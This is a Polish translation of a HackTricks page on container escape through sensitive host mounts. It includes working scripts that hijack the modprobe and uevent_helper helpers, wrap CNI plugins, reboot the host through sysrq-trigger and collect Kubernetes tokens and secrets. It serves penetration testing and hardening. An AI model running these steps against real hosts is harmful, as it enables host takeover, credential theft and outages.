# <span class="translation-source-anchor" id="sensitive-host-mounts"></span>Wrażliwe montowania hosta

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Omówienie

Montowania hosta stanowią jedną z najważniejszych praktycznych powierzchni ucieczki z kontenera, ponieważ często niweczą starannie odizolowany widok procesu, zapewniając mu bezpośredni wgląd w zasoby hosta. Niebezpieczne przypadki nie ograniczają się do `/`. Montowania bind `/proc`, `/sys`, `/var`, gniazd środowiska uruchomieniowego, stanu zarządzanego przez kubelet lub ścieżek powiązanych z urządzeniami mogą udostępnić mechanizmy kontroli jądra, dane uwierzytelniające, systemy plików sąsiednich kontenerów i interfejsy zarządzania środowiskiem uruchomieniowym.

Ta strona jest oddzielona od stron poświęconych poszczególnym zabezpieczeniom, ponieważ model nadużyć obejmuje wiele obszarów. Montowanie hosta z prawem zapisu jest niebezpieczne częściowo ze względu na przestrzenie nazw montowań, częściowo ze względu na przestrzenie nazw użytkowników, częściowo ze względu na zakres ochrony AppArmor lub SELinux, a częściowo ze względu na dokładną ścieżkę hosta, która została udostępniona. Ujęcie tego zagadnienia jako osobnego tematu znacznie ułatwia analizę powierzchni ataku.

Porównaj też katalog hosta z prawem zapisu z odpowiadającą mu ścieżką wewnątrz każdego kontenera. Jeśli jest zamontowany na katalogu zawierającym wykonywalne skrypty startowe, użytkownik hosta z niższymi uprawnieniami może być w stanie umieścić tam kod, który punkt wejścia kontenera z wyższymi uprawnieniami załaduje przy następnym ponownym uruchomieniu. Potwierdź dokładne źródło i cel montowania bind, uprawnienia do zapisu i przeszukiwania katalogu, pętlę punktu wejścia oraz wymóg dotyczący pliku wykonywalnego, identyfikator UID środowiska uruchomieniowego i rzeczywisty czynnik wyzwalający ponowne uruchomienie. UID 0 w kontenerze nie oznacza automatycznie UID 0 na hoście; wpływ na hosta zależy od mapowania w przestrzeni nazw użytkowników i polityki montowania. Przegląd pasywny powinien uwzględniać ścieżki i uprawnienia, ale nie powinien polegać na zapisywaniu skryptu ani ponownym uruchamianiu obciążenia.

Kontener z systemem Linux może działać wewnątrz maszyny wirtualnej do zarządzania, która udostępnia część systemu plików osobnego hosta z systemem Windows. [Foldery współdzielone VirtualBox](https://docs.oracle.com/en/virtualization/virtualbox/7.1/user/guestadditions.html) to jeden ze sposobów, w jaki pliki hosta stają się widoczne w systemie gościa, ale root w tej maszynie wirtualnej nadal jest odrębną tożsamością od administratora systemu Windows. Jeśli udział udostępnia możliwy do odczytu prywatny klucz SSH użytkownika, potraktuj go jako trop dotyczący danych uwierzytelniających: zweryfikuj dokładne montowanie oparte na hoście, właściciela klucza i dostęp do niego, odpowiadające mu konto, a także **efektywną** politykę autoryzowanych kluczy serwera SSH w systemie Windows, zanim uznasz, że umożliwia ona logowanie do hosta. Współczesny [Windows OpenSSH](https://learn.microsoft.com/en-us/windows-server/administration/openssh/openssh_keymanagement) często korzysta z osobnego pliku `administrators_authorized_keys` dla kont administratorów. Nie umieszczaj treści kluczy prywatnych w standardowych wynikach enumeracji; do wstępnej pasywnej analizy wystarczą metadane montowania i ścieżki klucza.

## <span class="translation-source-anchor" id="proc-exposure"></span>Ujawnienie `/proc`

procfs zawiera zarówno zwykłe informacje o procesach, jak i interfejsy kontroli jądra o dużym wpływie. Montowanie bind, takie jak `-v /proc:/host/proc`, lub widok kontenera udostępniający nieoczekiwane wpisy proc z prawem zapisu może więc prowadzić do ujawnienia informacji, odmowy usługi lub bezpośredniego wykonania kodu na hoście.

Ważne ścieżki procfs obejmują:

- `/proc/sys/kernel/core_pattern`
- `/proc/sys/kernel/modprobe`
- `/proc/sys/vm/panic_on_oom`
- `/proc/sys/fs/binfmt_misc/` (zwłaszcza `register` i `status`)
- `/proc/config.gz`
- `/proc/sysrq-trigger`
- `/proc/kmsg`
- `/proc/kallsyms`
- `/proc/[pid]/mem`
- `/proc/kcore`
- `/proc/sched_debug`
- `/proc/[pid]/mountinfo`

### <span class="translation-source-anchor" id="abuse"></span>Nadużycie

Zacznij od sprawdzenia, które ważne wpisy procfs są widoczne lub dostępne do zapisu:

```bash
for p in \
  /proc/sys/kernel/core_pattern \
  /proc/sys/kernel/modprobe \
  /proc/sys/fs/binfmt_misc/status \
  /proc/sys/fs/binfmt_misc/register \
  /proc/sysrq-trigger \
  /proc/kmsg \
  /proc/kallsyms \
  /proc/kcore \
  /proc/sched_debug \
  /proc/1/mountinfo \
  /proc/config.gz; do
  [ -e "$p" ] && ls -l "$p"
done
```

Te ścieżki są interesujące z różnych powodów. `core_pattern`, `modprobe` i `binfmt_misc` mogą stać się ścieżkami do wykonywania kodu na hoście, jeśli są zapisywalne. `kallsyms`, `kmsg`, `kcore` i `config.gz` są cennymi źródłami informacji rozpoznawczych przy wykorzystywaniu luk w jądrze. `sched_debug` i `mountinfo` ujawniają informacje o procesach, cgroupach i systemie plików, które mogą pomóc odtworzyć układ hosta z wnętrza kontenera.

Praktyczne znaczenie każdej z tych ścieżek jest inne, a traktowanie ich tak, jakby wszystkie miały taki sam wpływ, utrudnia ocenę:

- `/proc/sys/kernel/core_pattern`
  Jeśli ta ścieżka jest zapisywalna, należy do najbardziej niebezpiecznych ścieżek procfs, ponieważ po awarii jądro uruchamia procedurę obsługi potoku. Kontener, który może ustawić `core_pattern` na ładunek zapisany w swojej warstwie nakładkowej lub w zamontowanej ścieżce hosta, często może uzyskać możliwość wykonywania kodu na hoście. Zobacz także [read-only-paths.md](protections/read-only-paths.md), gdzie znajduje się osobny przykład.
- `/proc/sys/kernel/modprobe`
  Ta ścieżka określa pomocniczy program przestrzeni użytkownika, którego jądro używa, gdy musi uruchomić mechanizm ładowania modułów. Jeśli ścieżka jest zapisywalna z poziomu kontenera, a jej wartość jest interpretowana w kontekście hosta, może stać się kolejnym mechanizmem umożliwiającym wykonywanie kodu na hoście. Jest szczególnie interesująca w połączeniu z możliwością wywołania tej procedury pomocniczej.
- `/proc/sys/vm/panic_on_oom`
  Zwykle nie jest to skuteczny sposób na ucieczkę z kontenera, ale może spowodować odmowę usługi obejmującą cały host, zamieniając sytuacje OOM w panikę jądra.
- `/proc/sys/fs/binfmt_misc`
  Jeśli interfejs rejestracji jest zapisywalny, atakujący może zarejestrować procedurę obsługi dla wybranej wartości magicznej i uzyskać wykonywanie kodu w kontekście hosta po uruchomieniu pasującego pliku.
- `/proc/config.gz`
  Przydatny przy ocenie możliwości wykorzystania luk w jądrze. Pozwala ustalić, które podsystemy, mechanizmy ograniczające i opcjonalne funkcje jądra są włączone, bez konieczności dostępu do metadanych pakietów hosta.
- `/proc/sysrq-trigger`
  Przede wszystkim ścieżka prowadząca do odmowy usługi, ale bardzo poważna. Może natychmiast ponownie uruchomić hosta, wywołać panikę jądra lub w inny sposób zakłócić jego działanie.
- `/proc/kmsg`
  Ujawnia komunikaty z bufora pierścieniowego jądra. Przydatny do identyfikacji hosta, analizy awarii, a w niektórych środowiskach także do ujawniania informacji pomocnych przy wykorzystywaniu luk w jądrze.
- `/proc/kallsyms`
  Jest cennym źródłem informacji, gdy można go odczytać, ponieważ ujawnia informacje o eksportowanych symbolach jądra i może pomóc obejść założenia dotyczące losowania adresów podczas opracowywania exploitów jądra.
- `/proc/[pid]/mem`
  To bezpośredni interfejs dostępu do pamięci procesu. Jeśli można uzyskać dostęp do procesu docelowego przy spełnieniu wymaganych warunków podobnych do tych dla ptrace, możliwy może być odczyt lub modyfikacja pamięci innego procesu. Rzeczywisty wpływ zależy w dużej mierze od poświadczeń, `hidepid`, Yama i ograniczeń ptrace, więc jest to potężna, ale warunkowa ścieżka.
- `/proc/kcore`
  Udostępnia widok pamięci systemu przypominający obraz zrzutu pamięci. Plik jest ogromny i niewygodny w użyciu, ale jeśli można go w istotnym zakresie odczytać, oznacza to poważne narażenie pamięci hosta.
- `/dev/kmem` i `/dev/mem`
  To historycznie bardzo niebezpieczne interfejsy urządzeń **do bezpośredniego dostępu do pamięci** , a nie pliki procfs. W wielu nowoczesnych systemach nie występują lub podlegają ścisłym ograniczeniom, ale kontener, który może otworzyć ich kopię zamontowaną z hosta, powinien traktować takie narażenie jako krytyczne. Należy je analizować wraz z innymi wrażliwymi punktami montowania `/dev`, zamiast szukać nieistniejących ścieżek `/proc/kmem` lub `/proc/mem`.
- `/proc/sched_debug`
  Ujawnia informacje o planowaniu zadań i procesach, które mogą pozwolić zidentyfikować procesy hosta, nawet jeśli inne widoki procesów wyglądają na bardziej ograniczone, niż można by się spodziewać.
- `/proc/[pid]/mountinfo`
  Jest niezwykle przydatny do ustalenia, gdzie kontener faktycznie znajduje się na hoście, które ścieżki są oparte na warstwie nakładkowej oraz czy zapisowalny punkt montowania wskazuje na zawartość hosta, czy tylko na warstwę kontenera.

Jeśli można odczytać `/proc/[pid]/mountinfo` lub szczegóły nakładki, użyj ich, aby ustalić ścieżkę systemu plików kontenera widoczną z hosta:

```bash
cat /proc/self/mountinfo | head -n 50
mount | grep overlay
```

Te polecenia są przydatne, ponieważ wiele sztuczek umożliwiających wykonanie kodu na hoście wymaga przekształcenia ścieżki wewnątrz kontenera w odpowiadającą jej ścieżkę widzianą z perspektywy hosta.

### <span class="translation-source-anchor" id="example-preparing-a-modprobe-helper-path"></span>Pełny przykład: przygotowanie ścieżki pomocnika `modprobe`

Jeśli z kontenera można zapisywać do `/proc/sys/kernel/modprobe`, a ścieżka pomocnika jest interpretowana w kontekście hosta, można przekierować ją do ładunku kontrolowanego przez atakującego. Katalog upper nakładki musi wskazywać ścieżkę widoczną z hosta, a dowód działania musi zostać zapisany z powrotem w tej samej warstwie kontenera widocznej z hosta, jeśli kontener nie montuje również hostowego `/tmp`:

```bash
[ -w /proc/sys/kernel/modprobe ] || exit 1
host_path=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
[ -n "$host_path" ] || exit 1
original_modprobe=$(cat /proc/sys/kernel/modprobe)
cat > /tmp/modprobe-payload <<EOF
#!/bin/sh
id > "$host_path/tmp/modprobe.out"
EOF
chmod +x /tmp/modprobe-payload
echo "$host_path/tmp/modprobe-payload" > /proc/sys/kernel/modprobe
cat /proc/sys/kernel/modprobe
# Run only an authorized, lab-specific helper trigger here.
cat /tmp/modprobe.out
printf '%s\n' "$original_modprobe" > /proc/sys/kernel/modprobe
```

Dokładny sposób wyzwolenia zależy od celu i zachowania jądra; celowo nie jest zgadywany. Przed opuszczeniem laboratorium przywróć pierwotną wartość. Najważniejsze jest to, że zapisywalna ścieżka pomocnika może przekierować przyszłe wywołanie pomocnika jądra do treści pod ścieżką hosta kontrolowaną przez atakującego. Brak `upperdir` nakładki, ścieżka nierozpoznawalna przez hosta, montowanie sysctl tylko do odczytu lub jądro, które nigdy nie wywołuje wybranego pomocnika, przerywa ten łańcuch.

### <span class="translation-source-anchor" id="full-example-kernel-recon-with-kallsyms-kmsg-and-configgz"></span>Pełny przykład: rozpoznanie jądra za pomocą `kallsyms`, `kmsg` i `config.gz`

Jeśli celem jest ocena podatności na wykorzystanie, a nie natychmiastowe wydostanie się z kontenera:

```bash
head -n 20 /proc/kallsyms 2>/dev/null
dmesg 2>/dev/null | head -n 50
zcat /proc/config.gz 2>/dev/null | egrep 'IKCONFIG|BPF|USER_NS|SECCOMP|KPROBES' | head -n 50
```

Te polecenia pomagają ustalić, czy widoczne są użyteczne informacje o symbolach, czy ostatnie komunikaty jądra ujawniają interesujący stan oraz które funkcje i mechanizmy ochronne jądra zostały wkompilowane. Zwykle nie prowadzi to bezpośrednio do ucieczki, ale może znacznie skrócić analizę podatności jądra.

### <span class="translation-source-anchor" id="full-example-sysrq-host-reboot"></span>Pełny przykład: ponowne uruchomienie hosta za pomocą SysRq

Jeśli można zapisywać do `/proc/sysrq-trigger` i ścieżka ta działa w widoku hosta:

```bash
echo b > /proc/sysrq-trigger
```

Skutkiem jest natychmiastowe ponowne uruchomienie hosta. To nie jest subtelny przykład, ale wyraźnie pokazuje, że udostępnienie procfs może być znacznie poważniejsze niż ujawnienie informacji.

## <span class="translation-source-anchor" id="sys-exposure"></span>Udostępnienie `/sys`

sysfs udostępnia duże ilości informacji o stanie jądra i urządzeń. Niektóre ścieżki sysfs służą głównie do identyfikacji systemu, inne mogą wpływać na wykonywanie pomocników, działanie urządzeń, konfigurację modułów bezpieczeństwa lub stan oprogramowania układowego.

Do ścieżek sysfs o dużym znaczeniu należą:

- `/sys/kernel/uevent_helper`
- `/sys/class/thermal`
- `/sys/kernel/vmcoreinfo`
- `/sys/kernel/security`
- `/sys/firmware/efi/vars`
- `/sys/firmware/efi/efivars`
- `/sys/kernel/debug`

Te ścieżki są istotne z różnych powodów. `/sys/class/thermal` może wpływać na działanie zarządzania temperaturą, a tym samym na stabilność hosta w środowiskach z nieprawidłową konfiguracją. `/sys/kernel/vmcoreinfo` może ujawniać informacje o zrzutach awaryjnych i układzie jądra, przydatne do identyfikacji hosta na niskim poziomie. `/sys/kernel/security` to interfejs `securityfs` używany przez moduły bezpieczeństwa Linuksa, więc nieoczekiwany dostęp do niego może ujawniać lub zmieniać stan związany z MAC. Ścieżki zmiennych EFI mogą wpływać na ustawienia rozruchu przechowywane w oprogramowaniu układowym, co czyni je znacznie poważniejszymi niż zwykłe pliki konfiguracyjne. `debugfs` w `/sys/kernel/debug` jest szczególnie niebezpieczny, ponieważ jest celowo interfejsem przeznaczonym dla programistów i podlega znacznie mniejszym wymogom bezpieczeństwa niż interfejsy jądra przeznaczone dla środowisk produkcyjnych.

Każdy wpis sysfs z tej listy zależy od **jądra, konfiguracji i sprzętu**. Współczesne środowiska wirtualne często w ogóle nie udostępniają węzłów `uevent_helper`, zmiennych EFI ani wpisów urządzeń termicznych. Brakującą ścieżkę należy odnotować jako niespełniony warunek wstępny, zamiast zakładać, że przykład z innego jądra ma zastosowanie.

Przydatne polecenia do sprawdzenia tych ścieżek:

```bash
find /sys/kernel/security -maxdepth 3 -type f 2>/dev/null | head -n 50
find /sys/kernel/debug -maxdepth 3 -type f 2>/dev/null | head -n 50
find /sys/firmware/efi -maxdepth 3 -type f 2>/dev/null | head -n 50
find /sys/class/thermal -maxdepth 3 -type f 2>/dev/null | head -n 50
cat /sys/kernel/vmcoreinfo 2>/dev/null | head -n 20
```

Co sprawia, że te polecenia są interesujące:

- `/sys/kernel/security` może ujawnić, czy interfejs AppArmor, SELinux lub innego LSM jest widoczny w sposób, który powinien być dostępny wyłącznie na hoście.
- `/sys/kernel/debug` jest często najbardziej niepokojącym znaleziskiem w tej grupie. Jeśli `debugfs` jest zamontowany i dostępny do odczytu lub zapisu, należy spodziewać się szerokiej powierzchni dostępu do jądra, której dokładne ryzyko zależy od włączonych węzłów debugowania.
- Dostęp do zmiennych EFI zdarza się rzadziej, ale jeśli występuje, ma poważne konsekwencje, ponieważ dotyczy ustawień zapisanych w oprogramowaniu układowym, a nie zwykłych plików środowiska uruchomieniowego.
- `/sys/class/thermal` ma znaczenie głównie dla stabilności hosta i interakcji ze sprzętem, a nie dla prostego uciekania za pomocą poleceń powłoki.
- `/sys/kernel/vmcoreinfo` jest przede wszystkim źródłem informacji przydatnych do identyfikacji hosta i analizy awarii oraz poznania stanu jądra na niskim poziomie.

### <span class="translation-source-anchor" id="full-example-uevent_helper"></span>Pełny przykład: `uevent_helper`

`/sys/kernel/uevent_helper` zależy od jądra i jego konfiguracji, a w wielu współczesnych systemach nie występuje. Jeśli istnieje, jest zapisywalny i dostępny jest użyteczny mechanizm wyzwalający `uevent`, jądro może uruchomić helpera kontrolowanego przez atakującego. W danych potwierdzających należy użyć ścieżki widocznej zarówno z perspektywy hosta, jak i kontenera:

```bash
[ -w /sys/kernel/uevent_helper ] || exit 1
host_path=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
[ -n "$host_path" ] || exit 1
original_helper=$(cat /sys/kernel/uevent_helper)
cat > /evil-helper <<EOF
#!/bin/sh
id > "$host_path/output"
EOF
chmod +x /evil-helper
echo "$host_path/evil-helper" > /sys/kernel/uevent_helper
# This virtual-device path is a common lab trigger, but is not present everywhere.
uevent_file=/sys/class/mem/null/uevent
if [ ! -w "$uevent_file" ]; then
  printf '%s\n' "$original_helper" > /sys/kernel/uevent_helper
  echo "No writable, pre-approved uevent trigger was found" >&2
  exit 1
fi
echo change > "$uevent_file"
cat /output
printf '%s\n' "$original_helper" > /sys/kernel/uevent_helper
```

Działa to dlatego, że ścieżka helpera jest interpretowana z perspektywy hosta. Po wyzwoleniu helper działa w kontekście hosta, a nie wewnątrz bieżącego kontenera. `/sys/class/mem/null/uevent` jest konkretnym mechanizmem wyzwalającym w jądrach, które go udostępniają; inne urządzenia mogą udostępniać własne pliki `uevent`, ale nie wybieraj żadnego z nich w ciemno na prawdziwym sprzęcie. Przed opuszczeniem laboratorium przywróć pierwotną wartość. Nie zgłaszaj, że ta technika jest dostępna, jeśli plik helpera lub kontrolowany mechanizm wyzwalający nie istnieje.

## <span class="translation-source-anchor" id="var-exposure"></span>Dostęp do `/var`

Zamontowanie `/var` hosta w kontenerze jest często niedoceniane, ponieważ nie wygląda tak groźnie jak zamontowanie `/`. W praktyce może wystarczyć, by uzyskać dostęp do gniazd środowiska uruchomieniowego, katalogów migawek kontenerów, woluminów podów zarządzanych przez kubelet, rzutowanych tokenów kont kont serwisowych i systemów plików sąsiednich aplikacji. We współczesnych węzłach to właśnie w `/var` często znajdują się najciekawsze z operacyjnego punktu widzenia dane dotyczące kontenerów.

### <span class="translation-source-anchor" id="kubernetes-example"></span>Przykład z Kubernetes

Pod z `hostPath: /var` często może odczytywać rzutowane tokeny innych podów oraz zawartość migawek nakładkowych:

```bash
find /host-var/ -type f -iname '*.env*' 2>/dev/null
find /host-var/ -type f -iname '*token*' 2>/dev/null | grep kubernetes.io
cat /host-var/lib/kubelet/pods/<pod-id>/volumes/kubernetes.io~projected/<volume>/token 2>/dev/null
```

Te polecenia są przydatne, ponieważ pozwalają ustalić, czy zamontowany katalog udostępnia jedynie mało istotne dane aplikacji, czy też poświadczenia klastra o poważnych konsekwencjach. Odczytywalny token konta serwisowego może natychmiast zmienić lokalne wykonanie kodu w dostęp do API Kubernetes.

Jeśli token jest dostępny, sprawdź, do czego pozwala uzyskać dostęp, zamiast poprzestawać na jego znalezieniu:

```bash
TOKEN=$(cat /host-var/lib/kubelet/pods/<pod-id>/volumes/kubernetes.io~projected/<volume>/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api
```

Skutki mogą być znacznie poważniejsze niż lokalny dostęp do węzła. Token z szerokimi uprawnieniami RBAC może zmienić zamontowany katalog `/var` w sposób na przejęcie całego klastra.

### <span class="translation-source-anchor" id="docker-and-containerd-example"></span>Przykład z Dockerem i containerd

Na hostach Docker odpowiednie dane często znajdują się w `/var/lib/docker`, a na węzłach Kubernetes korzystających z containerd mogą znajdować się w `/var/lib/containerd` lub w ścieżkach specyficznych dla mechanizmu tworzenia migawek:

```bash
docker info 2>/dev/null | grep -i 'docker root\\|storage driver'
find /host-var/lib -maxdepth 5 -type f -iname '*.env*' 2>/dev/null | head -n 50
find /host-var/lib -maxdepth 8 -type f -iname 'index.html' 2>/dev/null | head -n 50
```

Jeśli zamontowany katalog `/var` udostępnia zapisywalną zawartość migawki innego obciążenia, atakujący może zmodyfikować pliki aplikacji, umieścić treści WWW lub zmienić skrypty startowe bez ingerowania w konfigurację bieżącego kontenera.

W **jednorazowym obciążeniu laboratoryjnym** zapisywalna zawartość migawki może posłużyć do zademonstrowania ingerencji w aplikację, odzyskania sekretów lub ruchu bocznego. Najpierw ustal, która migawka odpowiada identyfikatorowi kontenera środowiska uruchomieniowego, i nigdy nie edytuj migawki niezwiązanej z testem ani produkcyjnej:

```bash
echo '<html><body>pwned</body></html>' > /host-var/lib/containerd/io.containerd.snapshotter.v1.overlayfs/snapshots/<id>/fs/usr/share/nginx/html/index2.html 2>/dev/null
grep -Rni 'JWT_SECRET\\|TOKEN\\|PASSWORD' /host-var/lib 2>/dev/null | head -n 50
find /host-var/lib -type f \( -path '*/.ssh/*' -o -path '*/authorized_keys' \) 2>/dev/null | head -n 20
```

Te polecenia są przydatne, ponieważ pokazują trzy główne kategorie skutków zamontowania `/var`: ingerencję w aplikację, odzyskiwanie sekretów i ruch boczny do sąsiednich obciążeń.

Bezpośrednie zapisy migawek omijają standardowe zarządzanie stanem środowiska uruchomieniowego i mogą uszkodzić kontener lub zniszczyć dowody. Odtworzono lokalnie wykrywanie tylko do odczytu w Dockerze `overlay2`: znacznik zapisany w sąsiednim kontenerze jednorazowym pojawił się poniżej `/var/lib/docker/overlay2/<id>/diff/`. Rzeczywistą modyfikację migawki ogranicz do kontenera jednorazowego utworzonego na potrzeby tego testu.

## <span class="translation-source-anchor" id="kubelet-state-plugins-and-cni-paths"></span>Stan Kubeleta, wtyczki i ścieżki CNI

Montowanie `/var/lib/kubelet`, `/opt/cni/bin` lub `/etc/cni/net.d` często udostępniają uprzywilejowane DaemonSety, agenty CNI, wtyczki CSI działające na węzłach, operatory GPU i narzędzia pomocnicze pamięci masowej. Łatwo zlekceważyć te montowania jako „infrastrukturę węzła”, ale znajdują się bezpośrednio na ścieżce wykonywania nowych podów i często zawierają poświadczenia kubeleta, sekrety udostępnione jako woluminy, gniazda rejestracyjne oraz wykonywalne pliki binarne wtyczek działających po stronie hosta.

Do celów o dużej wartości należą:

- `/var/lib/kubelet/pki`
- `/var/lib/kubelet/pods`
- `/var/lib/kubelet/device-plugins/kubelet.sock`
- `/var/lib/kubelet/pod-resources/kubelet.sock`
- `/var/lib/kubelet/plugins`
- `/var/lib/kubelet/plugins_registry`
- `/opt/cni/bin`
- `/etc/cni/net.d`

Przydatne polecenia do przeglądu:

```bash
find /host-var/lib/kubelet -maxdepth 3 \( -type f -o -type s \) 2>/dev/null | \
  egrep 'pki|pods/.*/token|device-plugins|pod-resources|plugins(_registry)?' | head -n 100
ls -ld /host/opt/cni/bin /host/etc/cni/net.d 2>/dev/null
find /host/opt/cni/bin -maxdepth 1 -type f -perm /111 2>/dev/null
grep -RniE 'type|ipam|delegate' /host/etc/cni/net.d 2>/dev/null | head -n 50
```

Dlaczego te ścieżki są istotne:

- `/var/lib/kubelet/pki` może udostępniać certyfikaty klienta kubeleta i inne poświadczenia lokalne dla węzła, których czasami można ponownie użyć w komunikacji z serwerem API lub punktami końcowymi TLS kubeleta — zależnie od projektu klastra.<sup>[[1]](#references)</sup>
- `/var/lib/kubelet/pods` często zawiera tokeny kont usług udostępnione jako woluminy oraz zamontowane obiekty Secret sąsiednich podów działających na tym samym węźle.
- `/var/lib/kubelet/pod-resources/kubelet.sock` służy przede wszystkim do rozpoznania, ale jest do tego bardzo przydatny: ujawnia, które pody i kontenery aktualnie korzystają z procesorów GPU, stron pamięci o dużym rozmiarze, urządzeń SR-IOV i innych ograniczonych zasobów lokalnych węzła.<sup>[[1]](#references)</sup>
- `/var/lib/kubelet/device-plugins`, `/var/lib/kubelet/plugins` i `/var/lib/kubelet/plugins_registry` ujawniają, które wtyczki CSI, DRA i urządzeń są zainstalowane oraz z którymi gniazdami kubelet ma się komunikować. Jeśli te katalogi można zapisywać, a nie tylko odczytywać, zagrożenie staje się znacznie poważniejsze.<sup>[[1]](#references)</sup>
- `/opt/cni/bin` i `/etc/cni/net.d` znajdują się bezpośrednio na ścieżce konfiguracji sieci podów. Dostęp z prawem zapisu często stwarza możliwość późniejszego wykonania kodu na hoście, a nie tylko ujawnia konfigurację.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="full-example-writable-optcnibin"></span>Pełny przykład: zapisywalny katalog `/opt/cni/bin`

Jeśli katalog hosta z plikami binarnymi CNI jest zamontowany z prawem odczytu i zapisu, zastąpienie wtyczki może wystarczyć do uzyskania możliwości wykonywania kodu na hoście przy następnym utworzeniu przez kubelet piaskownicy poda na tym węźle:<sup>[[2]](#references)</sup>

```bash
plugin=$(find /host/opt/cni/bin -maxdepth 1 -type f -perm /111 | \
  grep -E '/(bridge|loopback|portmap|calico|flannel|cilium-cni)$' | head -n1)
[ -n "$plugin" ] || exit 1
mv "$plugin" "${plugin}.orig"
cat <<'EOF' > "$plugin"
#!/bin/sh
id > "$(dirname "$0")/.cni-triggered"
exec "$(dirname "$0")/$(basename "$0").orig" "$@"
EOF
chmod +x "$plugin"
echo "wait for the next pod scheduled on this node"
cat "$(dirname "$plugin")/.cni-triggered"
mv "${plugin}.orig" "$plugin"
rm -f "$(dirname "$plugin")/.cni-triggered"
```

Nie jest to tak natychmiastowe jak zamontowane `docker.sock`, ale w przejętych podach infrastruktury Kubernetes często jest bardziej realistyczne. Znacznik jest zapisywany obok zamontowanej wtyczki, dzięki czemu kontener może go odczytać nawet bez montowania katalogu głównego hosta ani hostowego `/tmp`. Opakowujący skrypt zachowuje oryginalne argumenty i standardowe wejście, a następnie przykład przywraca oryginalny plik binarny. Najważniejsze jest to, że zmodyfikowany plik binarny zostanie później uruchomiony przez proces konfiguracji sieci hosta, a nie przez bieżący kontener. Używaj wyłącznie jednorazowego węzła, ponieważ nieprawidłowy skrypt opakowujący może uniemożliwić skonfigurowanie sieci nowym piaskownicom podów.

## <span class="translation-source-anchor" id="runtime-sockets"></span>Gniazda środowiska uruchomieniowego

Wrażliwe montowania hosta często obejmują gniazda środowiska uruchomieniowego, a nie całe katalogi. Są tak istotne, że warto wyraźnie powtórzyć tę informację:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/run/buildkit/buildkitd.sock
/var/run/kubelet.sock
/run/firecracker-containerd.sock
```

Pełny przebieg wykorzystania podatności po zamontowaniu jednego z tych gniazd opisano w dokumencie [runtime-api-and-daemon-exposure.md](runtime-api-and-daemon-exposure.md).

Szybki schemat pierwszej interakcji:

```bash
docker -H unix:///host/run/docker.sock version 2>/dev/null
ctr --address /host/run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///host/var/run/crio/crio.sock ps 2>/dev/null
```

Jeśli którakolwiek z tych prób się powiedzie, droga od „zamontowanego gniazda” do „uruchomienia bardziej uprzywilejowanego kontenera równorzędnego” jest zazwyczaj znacznie krótsza niż jakakolwiek droga ucieczki z jądra.

Ten sam dostęp do demona może również umożliwić **utrzymanie dostępu do hosta**. Kontener pomocniczy z zapisywalnym montowaniem wiążącym główny katalog systemu hosta może otrzymywać pliki za pomocą `docker cp`, a następnie użyć `docker exec`, aby umieścić klucz SSH, jednostkę usługi lub inny plik zapewniający utrzymanie dostępu w zamontowanej ścieżce hosta. Granica bezpieczeństwa wynika z uprawnień demona do tworzenia montowania hosta; `docker cp` służy jedynie do umieszczenia pliku pośrednio. Po udostępnieniu gniazda środowiska uruchomieniowego sprawdź zarówno nowo utworzone kontenery, jak i zapisy w ścieżkach uwierzytelniania lub uruchamiania hosta.

## <span class="translation-source-anchor" id="writable-host-path-task-hijack"></span>Przejęcie zadania przez zapisywalną ścieżkę hosta

Aby zapisywalne montowanie hosta było niebezpieczne, nie musi udostępniać `/`. Jeśli zamontowana ścieżka zawiera skrypty, pliki konfiguracyjne, haki, wtyczki lub pliki później wykorzystywane przez zaplanowane zadanie albo usługę działającą po stronie hosta, kontener może być w stanie zmienić to, co host uruchamia.

Ogólny przebieg analizy:

```bash
mount | grep -E ' /host|/mnt|/shared|/opt|/var '
find /host /mnt /shared -maxdepth 4 -type f -writable 2>/dev/null | head -n 50
grep -RniE 'cron|systemd|ExecStart|sh |bash |python|backup|hook|plugin' /host /mnt /shared 2>/dev/null | head -n 50
```

Jeśli plik z prawem zapisu jest wykorzystywany przez proces hosta, podczas testów zadbaj o to, by ładunek był prosty i łatwy do zaobserwowania:

```bash
printf '#!/bin/sh\nid >/tmp/host-task-check\n' > /host/path/to/hook.sh
chmod +x /host/path/to/hook.sh
```

Istotna jest granica zaufania: zapis odbywa się wewnątrz kontenera, ale wykonanie następuje później w kontekście usługi hosta. W ten sposób wąska ścieżka hostPath lub montowanie wiążące stają się mechanizmem umożliwiającym opóźnione wykonanie kodu na hoście.

## <span class="translation-source-anchor" id="root-owned-files-on-a-shared-host-path"></span>Pliki należące do roota we współdzielonej ścieżce hosta

Konto kontenera, które może uzyskać uprawnienia roota, może umieścić plik należący do roota w zapisywalnej ścieżce używanej również przez hosta. Jeśli UID 0 w kontenerze mapuje się na UID 0 hosta, oba widoki odnoszą się do tego samego pliku, a montowanie hosta zezwala na wykonywanie plików SUID, użytkownik hosta, który może uruchomić należący do roota plik wykonywalny SUID z tej ścieżki, może przekroczyć granicę uprawnień hosta. W przypadku tego konkretnego problemu z własnością pliku kontener nie musi działać z opcją `--privileged`. Zobacz [mapowania przestrzeni nazw użytkowników](protections/namespaces/user-namespace.md) i osobne omówienie [SUID](privileged-containers.md), aby poznać dodatkowe warunki.

Sprawdź ścieżkę **z obu stron**: porównaj właściciela i tożsamość nieszkodliwego pliku, sprawdź `uid_map` i `gid_map` kontenera oraz skontroluj opcje montowania i zasady wykonywania plików na hoście. `rw` po stronie kontenera bez `nosuid` oznacza jedynie potencjalne zagrożenie; nie potwierdza własności pliku na hoście, flag montowania hosta, dostępu użytkownika hosta ani tego, czy AppArmor/SELinux blokuje wykonanie. `noexec` ogranicza wykonywanie w widoku, w którym ma zastosowanie. Znaczniki `shared:` i `master:` w `/proc/self/mountinfo` opisują propagację montowania, a nie to, czy zawartość pliku jest współdzielona z hostem. Montowanie wiążące może nie mieć tych znaczników. Ponowne użycie poświadczeń umożliwiające zalogowanie się do hosta to odrębny etap, niezwiązany z granicą uprawnień dotyczącą współdzielonego pliku.

